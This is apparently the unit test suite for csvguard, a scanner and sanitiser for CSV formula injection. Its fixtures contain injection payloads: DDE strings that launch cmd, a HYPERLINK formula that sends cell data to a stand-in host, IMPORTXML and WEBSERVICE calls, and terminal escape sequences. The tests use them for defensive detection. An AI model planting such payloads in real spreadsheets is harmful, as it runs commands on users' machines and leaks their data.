import io
import json
import os
import shutil
import stat
import sys
import tempfile
import unittest
from contextlib import redirect_stdout, redirect_stderr

import csvguard


def write(p, data):
    if isinstance(data, str):
        data = data.encode("utf-8")
    with open(p, "wb") as f:
        f.write(data)


def read(p):
    with open(p, "rb") as f:
        return f.read()


class Base(unittest.TestCase):
    def setUp(self):
        self.dir = tempfile.mkdtemp(prefix="csvguard-test-")
        self.addCleanup(shutil.rmtree, self.dir, True)
        self.opts = csvguard.build_parser().parse_args(["x"])

    def path(self, name):
        return os.path.join(self.dir, name)

    def scan(self, text, name="t.csv", **over):
        p = self.path(name)
        write(p, text)
        for k, v in over.items():
            setattr(self.opts, k, v)
        return csvguard.check_file(p, self.opts)

    def cli(self, *args):
        out, err = io.StringIO(), io.StringIO()
        with redirect_stdout(out), redirect_stderr(err):
            code = csvguard.main(list(args))
        return code, out.getvalue()


def cells(rep):
    return [(f["cell"], f["rule"]) for f in rep["findings"]]


class PrefixTests(Base):
    def test_clean_file(self):
        rep = self.scan("name,age\nalice,30\nbob,25\n")
        self.assertEqual(rep["findings"], [])
        self.assertEqual((rep["rows"], rep["max_columns"]), (3, 2))

    def test_equals(self):
        rep = self.scan("a,b\n1,=1+1\n")
        self.assertEqual(cells(rep), [("B2", "formula-prefix")])

    def test_at_sign(self):
        rep = self.scan("@SUM(A1:A2)\n")
        self.assertEqual(cells(rep), [("A1", "formula-prefix")])

    def test_plus_formula(self):
        rep = self.scan("+SUM(1,2)\n".replace(",", ";"), delimiter=",")
        self.assertEqual(rep["findings"][0]["severity"], "MEDIUM")

    def test_minus_formula(self):
        rep = self.scan('"-2+3+cmd(x)"\n')
        self.assertEqual(rep["findings"][0]["rule"], "formula-prefix")

    def test_tab_prefix(self):
        rep = self.scan('a,"\tx"\n')
        self.assertEqual(cells(rep), [("B1", "tab-cr-prefix")])

    def test_cr_prefix(self):
        rep = self.scan('a,"\rx"\n')
        self.assertEqual(cells(rep), [("B1", "tab-cr-prefix")])

    def test_tab_then_equals(self):
        rep = self.scan('a,"\t=1+1"\n')
        self.assertEqual(rep["findings"][0]["rule"], "tab-cr-prefix")

    def test_quoted_formula(self):
        rep = self.scan('a,"=1+1"\n')
        self.assertEqual(cells(rep), [("B1", "formula-prefix")])

    def test_after_literal_quote(self):
        rep = self.scan('a,"""=1+1"\n')
        self.assertEqual(cells(rep), [("B1", "obfuscated-prefix")])

    def test_after_leading_space(self):
        rep = self.scan('a,   =1+1\n')
        self.assertEqual(cells(rep), [("B1", "obfuscated-prefix")])

    def test_after_zero_width_and_nbsp(self):
        rep = self.scan("a,​=1+1\nb, @x\n")
        self.assertEqual([f["rule"] for f in rep["findings"]], ["obfuscated-prefix"] * 2)

    def test_after_control_char(self):
        rep = self.scan('a,"\x01=1+1"\n')
        self.assertEqual(rep["findings"][0]["rule"], "obfuscated-prefix")

    def test_apostrophe_prefix_is_safe(self):
        self.assertEqual(self.scan("a,'=1+1\n")["findings"], [])

    def test_equals_mid_cell_is_safe(self):
        self.assertEqual(self.scan("a,x=1+1\n")["findings"], [])

    def test_empty_and_whitespace_cells(self):
        self.assertEqual(self.scan("a,,  ,\n")["findings"], [])


class DangerTests(Base):
    def test_dde_cmd(self):
        rep = self.scan("=cmd|' /C calc'!A0\n")
        self.assertEqual((rep["findings"][0]["rule"], rep["findings"][0]["severity"]), ("dde", "HIGH"))

    def test_dde_plus_and_at(self):
        rep = self.scan("+cmd|' /C calc'!A0\n@SUM(1+1)*cmd|' /C calc'!A0\n")
        self.assertEqual([f["rule"] for f in rep["findings"]], ["dde", "dde"])

    def test_dde_function(self):
        rep = self.scan('"=DDE(""cmd"";""/C calc"";""x"")"\n')
        self.assertEqual(rep["findings"][0]["rule"], "dde")

    def test_hyperlink(self):
        rep = self.scan('"=HYPERLINK(""http://example.test/?d=""&A1,""click"")"\n')
        self.assertEqual((rep["findings"][0]["rule"], rep["findings"][0]["severity"]),
                         ("dangerous-function", "HIGH"))

    def test_importxml_and_webservice(self):
        rep = self.scan('"=IMPORTXML(""http://example.test/x"",""//a"")"\n=WEBSERVICE("http://example.test/")\n')
        self.assertEqual([f["rule"] for f in rep["findings"]], ["dangerous-function"] * 2)

    def test_function_case_insensitive(self):
        rep = self.scan('"=hyperlink(""http://example.test"")"\n')
        self.assertEqual(rep["findings"][0]["rule"], "dangerous-function")

    def test_dangerous_after_obfuscation(self):
        rep = self.scan('" =cmd|\' /C calc\'!A0"\n')
        self.assertEqual(rep["findings"][0]["rule"], "dde")

    def test_function_name_not_in_formula_is_safe(self):
        self.assertEqual(self.scan("a,use HYPERLINK( in text\n")["findings"], [])


class NumericTests(Base):
    def test_plain_numbers_not_findings(self):
        rep = self.scan("-5,+1.5,-.5,-1e-3,+7,-5%,-0\n")
        self.assertEqual(rep["findings"], [])

    def test_thousands_and_decimal_comma(self):
        rep = self.scan('"-1,234.50","+1,000","-5,5"\n', delimiter=",")
        self.assertEqual(rep["findings"], [])

    def test_strict_flags_numbers(self):
        rep = self.scan("-5,+1.5,3\n", strict=True)
        self.assertEqual([f["rule"] for f in rep["findings"]], ["numeric-sign-prefix"] * 2)

    def test_not_plainly_numeric(self):
        rep = self.scan("-5+3,+1.5.2,-5abc\n")
        self.assertEqual(len(rep["findings"]), 3)

    def test_plain_sign_text_is_low(self):
        rep = self.scan("-Alice,+1 555 123 4567\n")
        self.assertEqual([f["severity"] for f in rep["findings"]], ["LOW", "LOW"])

    def test_numeric_with_leading_space_not_flagged(self):
        self.assertEqual(self.scan("a, -5\n")["findings"], [])


class ParserTests(Base):
    def test_coordinates_multiline_quoted(self):
        rep = self.scan('h1,h2\n"line1\nline2",=1\nz,=2\n')
        self.assertEqual([(f["cell"], f["row"], f["col"], f["line"]) for f in rep["findings"]],
                         [("B2", 2, 2, 2), ("B3", 3, 2, 4)])

    def test_crlf_and_lone_cr_rows(self):
        rep = self.scan("a,b\r\n=1,x\r=2,y\n")
        self.assertEqual([f["cell"] for f in rep["findings"]], ["A2", "A3"])

    def test_column_letters(self):
        self.assertEqual(csvguard.col_letters(1), "A")
        self.assertEqual(csvguard.col_letters(26), "Z")
        self.assertEqual(csvguard.col_letters(27), "AA")
        self.assertEqual(csvguard.col_letters(703), "AAA")

    def test_escaped_quotes_inside(self):
        rep = self.scan('a,"he said ""hi"", ok",=1\n')
        self.assertEqual([f["cell"] for f in rep["findings"]], ["C1"])

    def test_semicolon_sniffed(self):
        rep = self.scan("a;b;c\n1;=2;3\n")
        self.assertEqual(rep["delimiter"], ";")
        self.assertEqual(rep["findings"][0]["cell"], "B2")

    def test_tsv_by_extension(self):
        rep = self.scan("a\tb\n1\t=2\n", name="t.tsv")
        self.assertEqual(rep["delimiter"], "\t")
        self.assertEqual(rep["findings"][0]["cell"], "B2")

    def test_explicit_pipe_delimiter(self):
        rep = self.scan("a|b\n1|@x\n", delimiter="|")
        self.assertEqual(rep["findings"][0]["cell"], "B2")

    def test_trailing_delimiter_and_no_final_newline(self):
        rep = self.scan("a,b,\n=1,2,")
        self.assertEqual([f["cell"] for f in rep["findings"]], ["A2"])

    def test_unterminated_quote(self):
        rep = self.scan('a,"=1+1\nb,c\n')
        rules = [f["rule"] for f in rep["findings"]]
        self.assertIn("unterminated-quote", rules)
        self.assertIn("formula-prefix", rules)

    def test_empty_file(self):
        rep = self.scan("")
        self.assertEqual((rep["rows"], rep["findings"]), (0, []))

    def test_binary_input_does_not_crash(self):
        rep = self.scan(bytes(range(256)) * 50)
        self.assertIsNone(rep["error"])
        self.assertTrue(rep["encoding"].startswith("latin-1"))

    def test_only_delimiters(self):
        rep = self.scan(",,,\n,,,\n")
        self.assertEqual((rep["rows"], rep["findings"]), (2, []))


class HugeCellTests(Base):
    def test_huge_cell_flagged_and_fast(self):
        rep = self.scan("a," + "x" * 2000000 + "\n1,=1\n")
        rules = [(f["cell"], f["rule"]) for f in rep["findings"]]
        self.assertIn(("B1", "oversized-cell"), rules)
        self.assertIn(("B2", "formula-prefix"), rules)

    def test_huge_quoted_cell_with_formula_start(self):
        rep = self.scan('"=' + "x" * 100000 + '"\n', max_cell=1000)
        self.assertEqual(sorted(f["rule"] for f in rep["findings"]), ["formula-prefix", "oversized-cell"])
        self.assertEqual(rep["findings"][0]["length"] if rep["findings"][0]["rule"] == "oversized-cell"
                         else rep["findings"][1]["length"], 100001)

    def test_snippet_is_truncated(self):
        rep = self.scan("=" + "A" * 5000 + "\n")
        self.assertLess(len(rep["findings"][0]["snippet"]), 100)

    def test_many_findings_capped(self):
        rep = self.scan("=1\n" * 500, max_findings=50)
        self.assertEqual(len(rep["findings"]), 50)
        self.assertEqual(rep["dropped_findings"], 450)
        self.assertEqual(rep["finding_total"], 500)

    def test_max_bytes(self):
        rep = self.scan("a,b\n" * 1000, max_bytes=100)
        self.assertIn("over --max-bytes", rep["error"])


class EncodingTests(Base):
    def test_utf8_bom(self):
        rep = self.scan(b"\xef\xbb\xbfa,b\n=1,2\n")
        self.assertEqual(rep["encoding"], "utf-8-sig")
        self.assertEqual(rep["findings"][0]["cell"], "A2")

    def test_bom_not_a_hiding_place(self):
        rep = self.scan(b"\xef\xbb\xbf=1+1,b\n")
        self.assertEqual(rep["findings"][0]["cell"], "A1")
        self.assertEqual(rep["findings"][0]["rule"], "formula-prefix")

    def test_utf16_le_bom(self):
        rep = self.scan(b"\xff\xfe" + "a,b\n=1,2\n".encode("utf-16-le"))
        self.assertEqual(rep["encoding"], "utf-16")
        self.assertEqual(rep["findings"][0]["cell"], "A2")

    def test_utf16_be_bom(self):
        rep = self.scan(b"\xfe\xff" + "a,b\n@x,2\n".encode("utf-16-be"))
        self.assertEqual(rep["findings"][0]["cell"], "A2")

    def test_utf32_bom(self):
        rep = self.scan(b"\xff\xfe\x00\x00" + "a,b\n=1,2\n".encode("utf-32-le"))
        self.assertEqual(rep["encoding"], "utf-32")
        self.assertEqual(rep["findings"][0]["cell"], "A2")

    def test_invalid_utf16_with_bom_is_error(self):
        rep = self.scan(b"\xff\xfe" + b"a\x00b")
        self.assertIn("not valid", rep["error"])

    def test_latin1_fallback(self):
        rep = self.scan(b"name,city\ncaf\xe9,=1\n")
        self.assertTrue(rep["encoding"].startswith("latin-1"))
        self.assertEqual(rep["findings"][0]["cell"], "B2")

    def test_forced_encoding(self):
        rep = self.scan("a,é\n=1,x\n".encode("cp1252"), encoding="cp1252")
        self.assertEqual(rep["encoding"], "cp1252")

    def test_non_ascii_cells_ok(self):
        self.assertEqual(self.scan("über,中文,б\n")["findings"], [])


class SanitizeTests(Base):
    def run_sanitize(self, text, name="in.csv", **kw):
        src = self.path(name)
        write(src, text)
        dst = self.path("out.csv")
        self.opts.sanitize = dst
        for k, v in kw.items():
            setattr(self.opts, k, v)
        rep = csvguard.check_file(src, self.opts)
        return rep, dst

    def test_sanitize_inserts_apostrophe(self):
        rep, dst = self.run_sanitize("a,b\n=1+1,-5\n@x,+y\n")
        self.assertEqual(read(dst), b"a,b\n'=1+1,-5\n'@x,'+y\n")
        self.assertEqual(rep["sanitized_to"], dst)

    def test_sanitize_quoted_cell_goes_inside_quotes(self):
        rep, dst = self.run_sanitize('a,"=1+1"\n')
        self.assertEqual(read(dst), b"a,\"'=1+1\"\n")

    def test_sanitize_preserves_line_endings_and_bytes(self):
        rep, dst = self.run_sanitize("a,b\r\n=1,x\r\n")
        self.assertEqual(read(dst), b"a,b\r\n'=1,x\r\n")

    def test_sanitized_output_is_clean_on_rescan(self):
        rep, dst = self.run_sanitize('a,"=1+1"\n=cmd|\' /C calc\'!A0,"\tx"\n  =2,@y\n')
        again = csvguard.check_file(dst, self.opts.__class__(**{**vars(self.opts), "sanitize": None}))
        self.assertEqual(again["findings"], [])

    def test_sanitize_strict_neutralises_numbers(self):
        rep, dst = self.run_sanitize("-5,+1.5\n", strict=True)
        self.assertEqual(read(dst), b"'-5,'+1.5\n")

    def test_sanitize_utf8_bom_roundtrip(self):
        rep, dst = self.run_sanitize(b"\xef\xbb\xbfa\n=1\n")
        self.assertEqual(read(dst), b"\xef\xbb\xbfa\n'=1\n")

    def test_sanitize_utf16_roundtrip(self):
        rep, dst = self.run_sanitize(b"\xff\xfe" + "a\n=1\n".encode("utf-16-le"))
        self.assertEqual(read(dst), b"\xff\xfe" + "a\n'=1\n".encode("utf-16-le"))

    def test_sanitize_latin1_roundtrip(self):
        rep, dst = self.run_sanitize(b"caf\xe9,=1\n")
        self.assertEqual(read(dst), b"caf\xe9,'=1\n")

    def test_sanitize_clean_file_is_identical_copy(self):
        rep, dst = self.run_sanitize("a,b\n1,2\n")
        self.assertEqual(read(dst), b"a,b\n1,2\n")

    def test_refuses_existing_output(self):
        src = self.path("in.csv")
        write(src, "=1\n")
        dst = self.path("out.csv")
        write(dst, "precious")
        self.opts.sanitize = dst
        rep = csvguard.check_file(src, self.opts)
        self.assertIn("refusing to overwrite", rep["error"])
        self.assertEqual(read(dst), b"precious")

    def test_refuses_input_as_output(self):
        src = self.path("in.csv")
        write(src, "=1\n")
        self.opts.sanitize = src
        rep = csvguard.check_file(src, self.opts)
        self.assertIn("must not be the input", rep["error"])
        self.assertEqual(read(src), b"=1\n")

    def test_refuses_symlink_to_input_as_output(self):
        src = self.path("in.csv")
        write(src, "=1\n")
        link = self.path("link.csv")
        os.symlink(src, link)
        self.opts.sanitize = link
        rep = csvguard.check_file(src, self.opts)
        self.assertTrue(rep["error"])
        self.assertEqual(read(src), b"=1\n")

    def test_refuses_dangling_symlink_output(self):
        src = self.path("in.csv")
        write(src, "=1\n")
        link = self.path("dangling.csv")
        os.symlink(self.path("nowhere"), link)
        self.opts.sanitize = link
        rep = csvguard.check_file(src, self.opts)
        self.assertIn("refusing to overwrite", rep["error"])
        self.assertFalse(os.path.exists(self.path("nowhere")))

    def test_no_temp_files_left_behind(self):
        self.run_sanitize("=1\n")
        self.assertEqual(sorted(os.listdir(self.dir)), ["in.csv", "out.csv"])

    def test_input_unchanged(self):
        rep, dst = self.run_sanitize("=1\n")
        self.assertEqual(read(self.path("in.csv")), b"=1\n")

    def test_output_in_missing_directory(self):
        src = self.path("in.csv")
        write(src, "=1\n")
        self.opts.sanitize = os.path.join(self.dir, "nodir", "o.csv")
        self.assertIn("cannot create output", csvguard.check_file(src, self.opts)["error"])

    def test_output_mode_not_executable(self):
        src = self.path("in.csv")
        write(src, "=1\n")
        os.chmod(src, 0o755)
        self.opts.sanitize = self.path("o.csv")
        csvguard.check_file(src, self.opts)
        self.assertEqual(stat.S_IMODE(os.stat(self.path("o.csv")).st_mode) & 0o111, 0)


class CliTests(Base):
    def test_exit_0(self):
        p = self.path("a.csv")
        write(p, "a,b\n1,2\n")
        code, out = self.cli(p)
        self.assertEqual(code, 0)
        self.assertIn("clean", out)

    def test_exit_1_and_coordinates(self):
        p = self.path("a.csv")
        write(p, "a,b\n1,=2\n")
        code, out = self.cli(p)
        self.assertEqual(code, 1)
        self.assertIn("B2", out)

    def test_exit_2_missing(self):
        self.assertEqual(self.cli(self.path("nope.csv"))[0], 2)

    def test_exit_2_directory(self):
        self.assertEqual(self.cli(self.dir)[0], 2)

    def test_exit_2_usage(self):
        self.assertEqual(self.cli()[0], 2)

    def test_exit_2_bad_encoding_name(self):
        p = self.path("a.csv")
        write(p, "a\n")
        self.assertEqual(self.cli("--encoding", "no-such-codec", p)[0], 2)

    def test_exit_2_sanitize_multiple_inputs(self):
        a, b = self.path("a.csv"), self.path("b.csv")
        write(a, "a\n")
        write(b, "b\n")
        self.assertEqual(self.cli("--sanitize", self.path("o.csv"), a, b)[0], 2)

    def test_json_output(self):
        p = self.path("a.csv")
        write(p, "=cmd|' /C calc'!A0\n")
        code, out = self.cli("--json", p)
        data = json.loads(out)
        self.assertEqual(code, 1)
        f = data["files"][0]["findings"][0]
        self.assertEqual((f["rule"], f["cell"], f["row"], f["col"]), ("dde", "A1", 1, 1))

    def test_cli_sanitize(self):
        p = self.path("a.csv")
        write(p, "=1\n")
        o = self.path("o.csv")
        code, out = self.cli("--sanitize", o, p)
        self.assertEqual(code, 1)
        self.assertEqual(read(o), b"'=1\n")
        self.assertIn("sanitized copy written", out)

    def test_cli_sanitize_refuses_overwrite_exit_2(self):
        p = self.path("a.csv")
        write(p, "=1\n")
        o = self.path("o.csv")
        write(o, "keep")
        self.assertEqual(self.cli("--sanitize", o, p)[0], 2)
        self.assertEqual(read(o), b"keep")

    def test_cli_strict_flag(self):
        p = self.path("a.csv")
        write(p, "-5\n")
        self.assertEqual(self.cli(p)[0], 0)
        self.assertEqual(self.cli("--strict", p)[0], 1)

    def test_text_output_escapes_terminal_sequences(self):
        p = self.path("a.csv")
        write(p, '"=\x1b[2J evil"\n')
        code, out = self.cli(p)
        self.assertNotIn("\x1b", out)

    def test_hostile_filename_escaped(self):
        p = self.path("bad\x1bname.csv")
        write(p, "=1\n")
        code, out = self.cli(p)
        self.assertNotIn("\x1b", out)

    def test_stdin_input(self):
        class FakeIn(object):
            buffer = io.BytesIO(b"a,=1\n")
        old = sys.stdin
        sys.stdin = FakeIn()
        try:
            code, out = self.cli("-")
        finally:
            sys.stdin = old
        self.assertEqual(code, 1)
        self.assertIn("B1", out)

    def test_multiple_files_error_wins(self):
        p = self.path("a.csv")
        write(p, "=1\n")
        self.assertEqual(self.cli(p, self.path("missing.csv"))[0], 2)

    def test_delimiter_option_names(self):
        p = self.path("a.csv")
        write(p, "a|b\n1|=2\n")
        code, out = self.cli("--json", "--delimiter", "pipe", p)
        self.assertEqual(json.loads(out)["files"][0]["findings"][0]["cell"], "B2")


if __name__ == "__main__":
    unittest.main()
